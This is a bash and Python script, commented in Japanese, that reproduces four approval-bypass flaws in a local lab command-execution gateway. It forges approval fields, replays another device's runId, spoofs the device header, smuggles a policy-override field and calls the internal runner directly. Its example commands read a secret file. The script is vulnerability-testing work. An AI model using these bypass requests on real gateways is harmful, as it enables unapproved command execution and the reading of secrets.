#!/usr/bin/env bash
# 脆弱な main ブランチで、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# 模擬実行ホストは実際のシェルを呼ばない。「実行した」とみなしたコマンドの文字列が実行記録表（run_log）に
# 書かれるかどうかだけを見る。/app/data/demo_secret.txt は架空のパスで、どのコンテナにも存在しない。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-36020}"
BASE_URL="http://127.0.0.1:${PORT}"
TAG="repro-$(date +%s)-${RANDOM}"
export BASE_URL TAG

for cmd in curl python3 docker; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-exec-approval-lab" and d.get("seed")=="exec-approval-v1" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-exec-approval-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

psql_su() {
  docker compose exec -T db psql -U postgres -d lab_exec -v ON_ERROR_STOP=1 -t -A -c "$1"
}

audit_denied_before="$(psql_su "SELECT count(*) FROM gateway_audit WHERE outcome <> 'pending' AND action NOT LIKE 'approval.%';")"
if ! [[ "$audit_denied_before" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read gateway_audit (got '${audit_denied_before}')" >&2
  exit 1
fi

echo "=== [1]-[3] Gateway: approval fields, approval binding and forwarded fields ==="
python3 - <<'PY'
import json, os, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]
TAG = os.environ["TAG"]


def call(method, path, token=None, payload=None, headers=None):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            raw, st = r.read().decode("utf-8"), r.status
    except urllib.error.HTTPError as e:
        raw, st = e.read().decode("utf-8"), e.code
    except (urllib.error.URLError, OSError) as e:
        sys.exit(f"FAIL: connection error on {method} {path}: {e}")
    try:
        return st, json.loads(raw) if raw else None
    except ValueError:
        return st, raw


def invoke(token, node, argv, extra=None, headers=None):
    params = {"command": argv, **(extra or {})}
    return call("POST", "/api/invoke", token, {"nodeId": node, "command": "system.run", "params": params}, headers)


def executed(marker):
    st, b = call("GET", f"/api/run-log?contains={marker}", "tok_approver")
    if st != 200 or not isinstance(b, dict):
        sys.exit(f"FAIL: could not read the run log (HTTP {st} {b})")
    return b.get("entries", [])


def approve(requester, argv, decision="allow-once"):
    st, req = call("POST", "/api/approvals", requester, {"command": argv})
    if st != 201 or not isinstance(req, dict) or "runId" not in req:
        sys.exit(f"FAIL: could not request an approval (HTTP {st} {req})")
    st, res = call("POST", f"/api/approvals/{req['runId']}/resolve", "tok_approver", {"decision": decision})
    if st != 200:
        sys.exit(f"FAIL: could not resolve approval {req['runId']} (HTTP {st} {res})")
    return req["runId"]


# 対照：承認の無い許可リスト外のコマンドは、実行ホストの既定（askFallback=deny）で止まる
argv = ["cat", "/app/data/demo_secret.txt", f"{TAG}-noflag"]
st, b = invoke("tok_laptop", "node-build", argv)
if st != 403 or executed(f"{TAG}-noflag"):
    sys.exit(f"FAIL: expected a plain request outside the allowlist to be refused, got HTTP {st} {b}")
print(f"  control: plain request for a command outside the allowlist -> HTTP {st} (refused as expected)")

# [1] 層1：承認の記録が無いのに approved / approvalDecision を付けると、そのまま実行記録に載る
argv = ["cat", "/app/data/demo_secret.txt", f"{TAG}-inject"]
st, b = invoke("tok_laptop", "node-build", argv, {"approved": True, "approvalDecision": "allow-always"})
rows = executed(f"{TAG}-inject")
if st != 200 or len(rows) != 1:
    sys.exit(f"FAIL: expected injected approval fields to be accepted, got HTTP {st} {b} rows={rows}")
print(f"REPRODUCED Layer 1: injected approved/approvalDecision without any approval record -> HTTP {st}, run_log decision={rows[0]['decision']!r}")

# [2] 層2：別の端末が承認を要求した runId を流用できる（検証しないヘッダでも端末を名乗れる）
argv = ["df", "-h", f"{TAG}-replay"]
run_id = approve("tok_laptop", argv)
st, b = invoke("tok_ci", "node-build", argv, {"runId": run_id, "approved": True, "approvalDecision": "allow-once"})
if st != 200 or len(executed(f"{TAG}-replay")) != 1:
    sys.exit(f"FAIL: expected another device to reuse runId {run_id}, got HTTP {st} {b}")
print(f"REPRODUCED Layer 2: runId {run_id} requested by dev-laptop-01 was reused by dev-ci-02 -> HTTP {st}"
      " (on main the gateway does not look at runId at all, so this line alone does not separate Layer 2 from Layer 1;"
      " the stored-requester check below is the Layer 2 evidence)")

argv = ["df", "-h", f"{TAG}-cli"]
run_id = approve("tok_cli_a", argv)
st, b = invoke("tok_cli_b", "node-build", argv, {"runId": run_id, "approved": True, "approvalDecision": "allow-once"})
if st != 200 or len(executed(f"{TAG}-cli")) != 1:
    sys.exit(f"FAIL: expected another CLI token to reuse runId {run_id}, got HTTP {st} {b}")
print(f"REPRODUCED Layer 2 (no device identity): runId {run_id} requested by one CLI token was reused by another -> HTTP {st}"
      " (same caveat: the gateway ignores runId on main)")

argv = ["df", "-h", f"{TAG}-header"]
st, req = call("POST", "/api/approvals", "tok_ci", {"command": argv}, {"X-Device-Id": "dev-laptop-01"})
if st != 201:
    sys.exit(f"FAIL: expected approval request with an unverified device header to be accepted, got HTTP {st} {req}")
print(f"  dev-ci-02 requested approval {req['runId']} with X-Device-Id: dev-laptop-01 -> HTTP {st} (stored requester is checked below)")

# [3] 層3：許可リストの外のフィールドが実行ホストまで届き、内部の制御フィールドで方針を上書きできる
argv = ["echo", f"{TAG}-fields"]
st, b = invoke("tok_laptop", "node-build", argv, {"injected": "lab-extra", "cwd": "/work"})
if st != 200:
    sys.exit(f"FAIL: expected an allowlisted command to run, got HTTP {st} {b}")
argv = ["cat", "/app/data/demo_secret.txt", f"{TAG}-smuggle"]
st, b = invoke("tok_laptop", "node-build", argv, {"security": "full"})
if st != 200 or len(executed(f"{TAG}-smuggle")) != 1:
    sys.exit(f"FAIL: expected params.security to override the node policy, got HTTP {st} {b}")
print(f"REPRODUCED Layer 3: params.security='full' reached the runner and ran a command outside the allowlist -> HTTP {st}")
PY

# 層2（未検証ヘッダ）：承認の記録の要求元が、トークンの端末ではなくヘッダで名乗った端末になっていること
requester="$(psql_su "SELECT coalesce(string_agg(coalesce(requested_by, '(null)'), ','), '') FROM approvals WHERE command_text = 'df -h ${TAG}-header';")"
if [[ "$requester" != "dev-laptop-01" ]]; then
  echo "FAIL: expected the approval requested by dev-ci-02 with X-Device-Id: dev-laptop-01 to be stored as dev-laptop-01, got '${requester}'" >&2
  exit 1
fi
echo "REPRODUCED Layer 2 (unverified header): an approval requested by dev-ci-02 was stored with requested_by='${requester}' (taken from X-Device-Id)"

inbox="$(psql_su "SELECT coalesce(string_agg(DISTINCT k, ',' ORDER BY k), '') FROM runner_inbox, jsonb_object_keys(params) AS k WHERE command_text = 'echo ${TAG}-fields';")"
if [[ "$inbox" != *injected* ]]; then
  echo "FAIL: expected the non-allowlisted field 'injected' to reach the runner, got keys '${inbox}'" >&2
  exit 1
fi
echo "REPRODUCED Layer 3: runner_inbox received keys [${inbox}] (including the non-allowlisted 'injected')"

audit_denied_after="$(psql_su "SELECT count(*) FROM gateway_audit WHERE outcome <> 'pending' AND action NOT LIKE 'approval.%';")"
if [[ "$audit_denied_after" != "$audit_denied_before" ]]; then
  echo "FAIL: expected no invoke decisions to be recorded on vulnerable main (before=${audit_denied_before}, after=${audit_denied_after})" >&2
  exit 1
fi
echo "REPRODUCED Layer 1 (no record): gateway_audit has no rows for the invoke requests above"

echo "=== [4] Layer 4: the runner trusts approval fields over its own deny policy ==="
python3 - <<'PY'
import json, os, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]
TAG = os.environ["TAG"]


def call(method, path, token=None, payload=None):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, json.loads(r.read().decode("utf-8"))
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read().decode("utf-8"))
        except ValueError:
            return e.code, None
    except (urllib.error.URLError, OSError) as e:
        sys.exit(f"FAIL: connection error on {method} {path}: {e}")


argv = ["date", f"{TAG}-kiosk"]
st, req = call("POST", "/api/approvals", "tok_laptop", {"command": argv})
if st != 201:
    sys.exit(f"FAIL: could not request an approval (HTTP {st} {req})")
st, res = call("POST", f"/api/approvals/{req['runId']}/resolve", "tok_approver", {"decision": "allow-once"})
if st != 200:
    sys.exit(f"FAIL: could not resolve the approval (HTTP {st} {res})")
params = {"command": argv, "runId": req["runId"], "approved": True, "approvalDecision": "allow-once"}
st, b = call("POST", "/api/invoke", "tok_laptop", {"nodeId": "node-kiosk", "command": "system.run", "params": params})
st2, log = call("GET", f"/api/run-log?contains={TAG}-kiosk", "tok_approver")
if st != 200 or st2 != 200 or len(log.get("entries", [])) != 1:
    sys.exit(f"FAIL: expected node-kiosk (security=deny) to run an approved command, got HTTP {st} {b}")
print(f"REPRODUCED Layer 4: node-kiosk is configured security=deny, but an approved request was recorded -> HTTP {st}")
PY

direct="$(docker compose exec -T -e TAG="$TAG" gateway python3 - <<'PY'
import json, os, urllib.error, urllib.request
url = os.environ.get("RUNNER_URL", "http://runner:8100") + "/invoke"
body = {"nodeId": "node-build", "command": "system.run",
        "params": {"command": ["cat", "/app/data/demo_secret.txt", os.environ["TAG"] + "-direct"],
                   "approved": True, "approvalDecision": "allow-always"}}
req = urllib.request.Request(url, data=json.dumps(body).encode(), headers={"Content-Type": "application/json"}, method="POST")
try:
    with urllib.request.urlopen(req, timeout=5) as r:
        print(r.status)
except urllib.error.HTTPError as e:
    print(e.code)
except (urllib.error.URLError, OSError):
    print("CONNECT_ERROR")
PY
)"
direct_rows="$(psql_su "SELECT count(*) FROM run_log WHERE command_text = 'cat /app/data/demo_secret.txt ${TAG}-direct';")"
if [[ "$direct" != "200" || "$direct_rows" != "1" ]]; then
  echo "FAIL: expected the runner to accept approval fields sent directly on the internal network (HTTP ${direct}, rows=${direct_rows})" >&2
  exit 1
fi
echo "REPRODUCED Layer 4: a request sent straight to the runner with approved=true (no approval record, no gateway check) was recorded"
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
